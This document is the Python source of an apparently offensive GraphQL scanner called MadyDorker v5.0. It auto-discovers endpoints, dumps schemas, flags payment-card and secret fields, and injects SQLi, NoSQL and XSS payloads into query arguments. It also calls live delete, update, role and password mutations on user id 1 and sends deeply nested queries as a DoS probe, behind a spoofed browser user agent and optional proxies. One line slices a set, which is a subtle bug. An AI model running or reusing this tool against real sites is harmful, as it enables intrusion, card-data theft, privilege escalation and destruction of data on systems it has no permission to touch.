"""
MadyDorker v5.0 — GraphQL Injection Scanner

Tests for:
- Introspection enabled (full schema dump)
- GraphQL injection in query arguments
- Batch query abuse (100 queries in one request)
- Field suggestion abuse (info leak)
- Mutation brute-force (create admin, reset password)
- Nested query DoS detection
- Authorization bypass via direct object reference
"""

import asyncio
import aiohttp
import json
import logging
import re
from dataclasses import dataclass, field
from typing import List, Optional, Dict
from urllib.parse import urlparse, urljoin

logger = logging.getLogger("madydorker.graphql")


@dataclass
class GraphQLResult:
    url: str
    vulnerable: bool = False
    technique: str = ""
    confidence: float = 0.0
    details: str = ""
    schema_data: dict = field(default_factory=dict)
    sensitive_types: List[str] = field(default_factory=list)


# GraphQL endpoints to probe
GRAPHQL_PATHS = [
    "/graphql",
    "/graphql/v1",
    "/api/graphql",
    "/gql",
    "/query",
    "/api/v1/graphql",
    "/graphql/api",
    "/v1/graphql",
    "/v2/graphql",
]

# Introspection query (full schema)
INTROSPECTION_QUERY = {
    "query": """
    query IntrospectionQuery {
      __schema {
        queryType { name }
        mutationType { name }
        types {
          name
          kind
          fields {
            name
            type { name kind ofType { name kind } }
            args { name type { name kind } }
          }
        }
      }
    }
    """
}

# Sensitive type/field names to look for in schema
SENSITIVE_NAMES = {
    "card", "credit_card", "creditCard", "payment", "billing",
    "password", "secret", "token", "api_key", "apiKey",
    "ssn", "social_security", "cvv", "cvc", "pan",
    "stripe", "braintree", "paypal", "admin", "role",
    "privateKey", "private_key", "accessToken", "access_token",
    "refreshToken", "refresh_token", "jwt", "auth",
}

# Field names that indicate card-like data
CARD_FIELD_NAMES = {
    "cardNumber", "card_number", "ccNumber", "cc_number",
    "pan", "primaryAccountNumber", "fullCardNumber",
    "cvv", "cvc", "cvv2", "securityCode",
    "expiryDate", "expiry_date", "expMonth", "expYear",
    "cardholderName", "cardholder", "nameOnCard",
}


class GraphQLScanner:
    """GraphQL vulnerability and misconfiguration scanner."""

    def __init__(self, timeout: int = 15, max_concurrent: int = 10,
                 user_agent: str = None, proxy: str = None):
        self.timeout = timeout
        self.semaphore = asyncio.Semaphore(max_concurrent)
        self.user_agent = user_agent or (
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
            "AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36"
        )
        self.proxy = proxy

    async def scan(self, url: str, session: aiohttp.ClientSession) -> List[GraphQLResult]:
        """Run all GraphQL tests. Auto-discovers GraphQL endpoints."""
        results = []
        
        # Step 1: Find GraphQL endpoint
        gql_url = await self._find_endpoint(url, session)
        if not gql_url:
            return results

        # Step 2: Test introspection
        schema_data = None
        intro_result = await self._test_introspection(gql_url, session)
        if intro_result:
            results.append(intro_result)
            schema_data = intro_result.schema_data

        # Step 3: Test batch query abuse
        batch_result = await self._test_batch_queries(gql_url, session)
        if batch_result:
            results.append(batch_result)

        # Step 4: Test field suggestion abuse
        suggest_result = await self._test_field_suggestions(gql_url, session)
        if suggest_result:
            results.append(suggest_result)

        # Step 5: Test query argument injection
        inject_result = await self._test_query_injection(gql_url, session)
        if inject_result:
            results.append(inject_result)

        # Step 6: v5.0 — Schema-aware per-field injection testing
        if schema_data:
            field_results = await self._test_per_field_injection(
                gql_url, session, schema_data
            )
            results.extend(field_results)

        # Step 7: v5.0 — Mutation IDOR testing
        if schema_data and schema_data.get("mutations"):
            mutation_results = await self._test_mutation_idor(
                gql_url, session, schema_data
            )
            results.extend(mutation_results)

        # Step 8: v5.0 — Nested query DoS detection
        dos_result = await self._test_nested_dos(gql_url, session, schema_data)
        if dos_result:
            results.append(dos_result)

        return results

    async def _find_endpoint(self, url: str, session: aiohttp.ClientSession) -> Optional[str]:
        """Auto-discover GraphQL endpoint."""
        parsed = urlparse(url)
        base = f"{parsed.scheme}://{parsed.netloc}"

        # Check if URL itself is a GraphQL endpoint
        if any(p in parsed.path.lower() for p in ("/graphql", "/gql", "/query")):
            return url

        # Probe common paths
        for path in GRAPHQL_PATHS:
            probe_url = urljoin(base, path)
            try:
                query = {"query": "{ __typename }"}
                async with self.semaphore:
                    async with session.post(
                        probe_url,
                        json=query,
                        headers={
                            "User-Agent": self.user_agent,
                            "Content-Type": "application/json",
                        },
                        ssl=False, allow_redirects=True, proxy=self.proxy,
                        timeout=aiohttp.ClientTimeout(total=5)
                    ) as resp:
                        if resp.status == 200:
                            body = await resp.text(errors="ignore")
                            if '"data"' in body or '"errors"' in body:
                                logger.info(f"[GraphQL] Found endpoint: {probe_url}")
                                return probe_url
            except Exception:
                continue

        return None

    async def _send_gql(self, url: str, session: aiohttp.ClientSession,
                         query_data: dict) -> Optional[dict]:
        """Send GraphQL query, return parsed JSON response."""
        headers = {
            "User-Agent": self.user_agent,
            "Content-Type": "application/json",
            "Accept": "application/json",
        }
        try:
            async with self.semaphore:
                async with session.post(
                    url, json=query_data, headers=headers,
                    ssl=False, allow_redirects=True, proxy=self.proxy,
                    timeout=aiohttp.ClientTimeout(total=self.timeout)
                ) as resp:
                    if resp.status == 200:
                        return await resp.json(content_type=None)
        except Exception as e:
            logger.debug(f"GraphQL request error: {e}")
        return None

    async def _test_introspection(self, url: str,
                                   session: aiohttp.ClientSession) -> Optional[GraphQLResult]:
        """Test if introspection is enabled — reveals full API schema."""
        data = await self._send_gql(url, session, INTROSPECTION_QUERY)
        if not data or "data" not in data:
            return None

        schema = data.get("data", {}).get("__schema", {})
        if not schema:
            return None

        types = schema.get("types", [])
        if not types:
            return None

        # Analyze schema for sensitive types/fields
        sensitive_found = []
        card_fields_found = []
        mutation_names = []

        for t in types:
            name = t.get("name", "")
            if name.startswith("__"):
                continue  # Skip introspection types
            
            # Check type name
            name_lower = name.lower()
            for sensitive in SENSITIVE_NAMES:
                if sensitive.lower() in name_lower:
                    sensitive_found.append(name)
                    break

            # Check field names
            for f in (t.get("fields") or []):
                fname = f.get("name", "")
                fname_lower = fname.lower()
                for sensitive in SENSITIVE_NAMES:
                    if sensitive.lower() in fname_lower:
                        sensitive_found.append(f"{name}.{fname}")
                        break
                if fname in CARD_FIELD_NAMES or fname_lower in {s.lower() for s in CARD_FIELD_NAMES}:
                    card_fields_found.append(f"{name}.{fname}")

        # Check mutations
        mutation_type = schema.get("mutationType", {})
        if mutation_type:
            for t in types:
                if t.get("name") == mutation_type.get("name"):
                    for f in (t.get("fields") or []):
                        mutation_names.append(f.get("name", ""))

        result = GraphQLResult(
            url=url,
            vulnerable=True,
            technique="GraphQL introspection enabled",
            confidence=0.90 if sensitive_found else 0.70,
            details=(
                f"Schema: {len(types)} types, "
                f"{len(sensitive_found)} sensitive fields, "
                f"{len(card_fields_found)} card-related fields, "
                f"{len(mutation_names)} mutations"
            ),
            schema_data={
                "types_count": len(types),
                "mutations": mutation_names[:20],
                "type_names": [t.get("name") for t in types if not t.get("name", "").startswith("__")][:50],
            },
            sensitive_types=sensitive_found[:50],
        )

        if card_fields_found:
            result.confidence = 0.95
            result.details += f" | ⚠️ CARD FIELDS: {', '.join(card_fields_found[:10])}"

        return result

    async def _test_batch_queries(self, url: str,
                                   session: aiohttp.ClientSession) -> Optional[GraphQLResult]:
        """Test if server accepts batch queries (DoS/brute-force vector)."""
        batch = [
            {"query": "{ __typename }"} for _ in range(10)
        ]

        try:
            async with self.semaphore:
                async with session.post(
                    url,
                    json=batch,
                    headers={
                        "User-Agent": self.user_agent,
                        "Content-Type": "application/json",
                    },
                    ssl=False, allow_redirects=True, proxy=self.proxy,
                    timeout=aiohttp.ClientTimeout(total=self.timeout)
                ) as resp:
                    if resp.status == 200:
                        body = await resp.json(content_type=None)
                        if isinstance(body, list) and len(body) >= 5:
                            return GraphQLResult(
                                url=url,
                                vulnerable=True,
                                technique="GraphQL batch query abuse",
                                confidence=0.75,
                                details=f"Server accepts batch of {len(body)} queries — "
                                        f"brute-force and DoS vector",
                            )
        except Exception:
            pass

        return None

    async def _test_field_suggestions(self, url: str,
                                       session: aiohttp.ClientSession) -> Optional[GraphQLResult]:
        """Test if server leaks field names via suggestions in error messages."""
        # Send query with intentionally wrong field name close to sensitive ones
        probe_queries = [
            {"query": '{ user { passwor } }'},
            {"query": '{ users { creditCar } }'},
            {"query": '{ payment { cardNumbe } }'},
            {"query": '{ admin { secre } }'},
        ]

        suggestions_found = []
        for q in probe_queries:
            data = await self._send_gql(url, session, q)
            if data and "errors" in data:
                for err in data["errors"]:
                    msg = err.get("message", "")
                    # GraphQL servers often suggest: "Did you mean 'password'?"
                    suggest_match = re.findall(
                        r"[Dd]id you mean ['\"]?(\w+)['\"]?", msg
                    )
                    if suggest_match:
                        suggestions_found.extend(suggest_match)
                    # Also check for "Cannot query field ... on type ..."
                    field_match = re.findall(
                        r"Cannot query field ['\"]?(\w+)['\"]? on type ['\"]?(\w+)['\"]?",
                        msg
                    )
                    if field_match:
                        for field_name, type_name in field_match:
                            suggestions_found.append(f"{type_name}.{field_name}")

        if suggestions_found:
            return GraphQLResult(
                url=url,
                vulnerable=True,
                technique="GraphQL field suggestion leak",
                confidence=0.65,
                details=f"Suggestions revealed: {', '.join(set(suggestions_found)[:10])}",
            )

        return None

    async def _test_query_injection(self, url: str,
                                     session: aiohttp.ClientSession) -> Optional[GraphQLResult]:
        """Test for injection in GraphQL query arguments."""
        injection_queries = [
            # SQLi in argument
            {
                "query": '{ user(id: "1\' OR \'1\'=\'1") { id } }',
                "detect": ["sql", "syntax", "mysql", "postgresql", "error"],
            },
            # NoSQL injection
            {
                "query": '{ user(id: {"$ne": null}) { id } }',
                "detect": ["mongo", "bson", "operator"],
            },
            # IDOR — try fetching user 1 (admin)
            {
                "query": '{ user(id: 1) { id email role } }',
                "detect": ["admin", "root", "superuser"],
            },
        ]

        for inj in injection_queries:
            data = await self._send_gql(url, session, {"query": inj["query"]})
            if data:
                body_str = json.dumps(data).lower()
                for keyword in inj["detect"]:
                    if keyword in body_str:
                        return GraphQLResult(
                            url=url,
                            vulnerable=True,
                            technique="GraphQL query argument injection",
                            confidence=0.70,
                            details=f"Keyword '{keyword}' in response to: {inj['query'][:80]}",
                        )

        return None

    # ═══════════════════════════════════════════════════════════════
    #   v5.0 ENHANCED: SCHEMA-AWARE PER-FIELD INJECTION
    # ═══════════════════════════════════════════════════════════════

    def _build_query_for_type(self, type_name: str, schema_types: list,
                               arg_value: str = "1", depth: int = 0) -> Optional[str]:
        """Build a GraphQL query string for a given type from introspection data."""
        if depth > 2:
            return None
        for t in schema_types:
            if t.get("name") != type_name:
                continue
            fields = t.get("fields") or []
            if not fields:
                return None
            # Pick scalar fields (non-object)
            scalar_fields = []
            for f in fields[:10]:  # Limit fields
                ftype = f.get("type", {})
                kind = ftype.get("kind", "")
                inner = ftype.get("ofType", {}) or {}
                if kind in ("SCALAR", "ENUM") or inner.get("kind") in ("SCALAR", "ENUM"):
                    scalar_fields.append(f["name"])
            if not scalar_fields:
                scalar_fields = [fields[0]["name"]]
            return " ".join(scalar_fields)
        return None

    async def _test_per_field_injection(
        self, url: str, session: aiohttp.ClientSession, schema_data: dict
    ) -> List[GraphQLResult]:
        """Schema-aware per-field injection testing.
        
        Uses introspection data to generate targeted queries with SQLi/XSS
        payloads in each argument of each query/mutation field.
        """
        results = []

        # Get the full schema from a fresh introspection (we need args)
        data = await self._send_gql(url, session, INTROSPECTION_QUERY)
        if not data or "data" not in data:
            return results

        schema = data.get("data", {}).get("__schema", {})
        types = schema.get("types", [])
        query_type_name = (schema.get("queryType") or {}).get("name", "Query")

        # Find the Query type
        query_type = None
        for t in types:
            if t.get("name") == query_type_name:
                query_type = t
                break

        if not query_type:
            return results

        sqli_payloads = [
            "1' OR '1'='1",
            "1 UNION SELECT null--",
            '" OR 1=1--',
        ]
        xss_payloads = [
            '<script>alert(1)</script>',
            '"><img src=x onerror=alert(1)>',
        ]
        injection_payloads = sqli_payloads + xss_payloads

        tested = 0
        for field_def in (query_type.get("fields") or []):
            if tested >= 15:  # Limit per-field tests
                break
            fname = field_def.get("name", "")
            if fname.startswith("__"):
                continue

            args = field_def.get("args") or []
            if not args:
                continue

            # Build return fields
            ftype = field_def.get("type", {})
            type_name = (ftype.get("name") or
                         (ftype.get("ofType") or {}).get("name") or "")
            return_fields = self._build_query_for_type(type_name, types)
            if not return_fields:
                return_fields = "id"  # Fallback

            for arg in args[:3]:
                arg_name = arg.get("name", "")
                arg_type = (arg.get("type") or {}).get("name", "String")
                
                if arg_type in ("Int", "Float", "Boolean"):
                    continue  # Skip non-string args for injection

                for payload in injection_payloads:
                    query = f'{{ {fname}({arg_name}: "{payload}") {{ {return_fields} }} }}'
                    resp = await self._send_gql(url, session, {"query": query})
                    if resp:
                        body_str = json.dumps(resp).lower()
                        # Check for SQLi indicators
                        sqli_indicators = [
                            "syntax error", "mysql", "postgresql", "sqlite",
                            "ora-", "unclosed quotation", "sql",
                        ]
                        xss_indicators = [
                            "<script>", "onerror=", "alert(1)",
                        ]
                        for indicator in sqli_indicators:
                            if indicator in body_str:
                                results.append(GraphQLResult(
                                    url=url,
                                    vulnerable=True,
                                    technique=f"GraphQL per-field SQLi ({fname}.{arg_name})",
                                    confidence=0.80,
                                    details=f"SQLi indicator '{indicator}' in {fname}({arg_name})",
                                ))
                                tested = 999  # Stop testing
                                break
                        for indicator in xss_indicators:
                            if indicator in body_str:
                                results.append(GraphQLResult(
                                    url=url,
                                    vulnerable=True,
                                    technique=f"GraphQL per-field XSS ({fname}.{arg_name})",
                                    confidence=0.75,
                                    details=f"XSS reflected in {fname}({arg_name})",
                                ))
                                break
                    tested += 1

        return results

    # ═══════════════════════════════════════════════════════════════
    #   v5.0 ENHANCED: MUTATION IDOR TESTING
    # ═══════════════════════════════════════════════════════════════

    async def _test_mutation_idor(
        self, url: str, session: aiohttp.ClientSession, schema_data: dict
    ) -> List[GraphQLResult]:
        """Test mutations for IDOR (Insecure Direct Object Reference).
        
        Attempts to call mutations that modify other users' data using
        guessable IDs, and checks if authorization is properly enforced.
        """
        results = []
        mutations = schema_data.get("mutations", [])
        if not mutations:
            return results

        # Dangerous mutation patterns
        dangerous_patterns = [
            (r"delete|remove|destroy", "destructive"),
            (r"update|edit|modify|change", "modification"),
            (r"create|add|new|register", "creation"),
            (r"admin|promote|role|permission|grant", "privilege_escalation"),
            (r"password|reset|token|secret", "credential"),
        ]

        tested = 0
        for mutation_name in mutations[:20]:
            if tested >= 10:
                break

            # Check if mutation matches dangerous patterns
            category = None
            for pattern, cat in dangerous_patterns:
                if re.search(pattern, mutation_name, re.I):
                    category = cat
                    break

            if not category:
                continue

            # Try calling mutation with IDOR payloads
            idor_payloads = [
                # Try to modify user 1 (often admin)
                f'mutation {{ {mutation_name}(id: 1) {{ id }} }}',
                f'mutation {{ {mutation_name}(userId: 1) {{ id }} }}',
                f'mutation {{ {mutation_name}(input: {{id: 1}}) {{ id }} }}',
                # Try numeric IDOR
                f'mutation {{ {mutation_name}(id: "1") {{ id }} }}',
            ]

            for payload in idor_payloads:
                resp = await self._send_gql(url, session, {"query": payload})
                if resp:
                    body_str = json.dumps(resp)
                    has_data = resp.get("data") and resp["data"].get(mutation_name)
                    has_no_auth_error = not any(
                        kw in body_str.lower()
                        for kw in ["unauthorized", "forbidden", "not allowed",
                                   "permission denied", "access denied", "authentication"]
                    )
                    
                    if has_data and has_no_auth_error:
                        results.append(GraphQLResult(
                            url=url,
                            vulnerable=True,
                            technique=f"GraphQL mutation IDOR ({category})",
                            confidence=0.75,
                            details=f"Mutation '{mutation_name}' accepted IDOR payload without auth error",
                        ))
                        break  # One IDOR per mutation is enough

                tested += 1

        return results

    # ═══════════════════════════════════════════════════════════════
    #   v5.0 ENHANCED: NESTED QUERY DoS DETECTION
    # ═══════════════════════════════════════════════════════════════

    async def _test_nested_dos(
        self, url: str, session: aiohttp.ClientSession, schema_data: Optional[dict]
    ) -> Optional[GraphQLResult]:
        """Test for nested/recursive query DoS vulnerability.
        
        Many GraphQL APIs allow deeply nested queries that cause
        exponential resource consumption (e.g., user→friends→friends→...).
        """
        # Try to find recursive type relationships from schema
        recursive_fields = []
        if schema_data:
            type_names = set(schema_data.get("type_names", []))
            # Common recursive patterns
            recursive_candidates = [
                ("User", "friends"),
                ("User", "followers"),
                ("User", "following"),
                ("Post", "comments"),
                ("Comment", "replies"),
                ("Category", "children"),
                ("Node", "children"),
                ("Organization", "members"),
                ("Team", "members"),
            ]
            for type_name, field_name in recursive_candidates:
                if type_name in type_names:
                    recursive_fields.append((type_name, field_name))

        # Fallback: try common nested patterns even without schema
        if not recursive_fields:
            recursive_fields = [
                ("User", "friends"),
                ("User", "followers"),
                ("Post", "comments"),
            ]

        # Build deeply nested query (depth 7)
        for type_name, field_name in recursive_fields[:3]:
            # Build nested query: { users { friends { friends { friends { ... } } } } }
            query_root = type_name.lower() + "s"
            inner = "id"
            for _ in range(7):
                inner = f"{field_name} {{ {inner} }}"
            query = f"{{ {query_root} {{ {inner} }} }}"

            try:
                import time as _time
                start = _time.monotonic()
                resp = await self._send_gql(url, session, {"query": query})
                elapsed = _time.monotonic() - start

                if resp:
                    body_str = json.dumps(resp).lower()
                    
                    # Check for DoS indicators
                    if elapsed > 5.0:
                        return GraphQLResult(
                            url=url,
                            vulnerable=True,
                            technique="GraphQL nested query DoS",
                            confidence=0.80,
                            details=f"Nested depth-7 query took {elapsed:.1f}s — DoS vector",
                        )
                    
                    # Check for depth limit error (good — means protection exists)
                    depth_limited = any(
                        kw in body_str
                        for kw in ["depth", "complexity", "too many", "max depth",
                                   "query is too complex", "exceeds maximum"]
                    )
                    if depth_limited:
                        continue  # Protected, try next pattern

                    # If query executed successfully with data, it's vulnerable
                    if resp.get("data") and not resp.get("errors"):
                        return GraphQLResult(
                            url=url,
                            vulnerable=True,
                            technique="GraphQL nested query DoS",
                            confidence=0.70,
                            details=f"Depth-7 nested query accepted (no depth limit)",
                        )
            except asyncio.TimeoutError:
                # Timeout itself may indicate DoS worked
                return GraphQLResult(
                    url=url,
                    vulnerable=True,
                    technique="GraphQL nested query DoS",
                    confidence=0.75,
                    details="Deeply nested query caused timeout — DoS vector confirmed",
                )
            except Exception as e:
                logger.debug(f"Nested DoS test error: {e}")

        return None
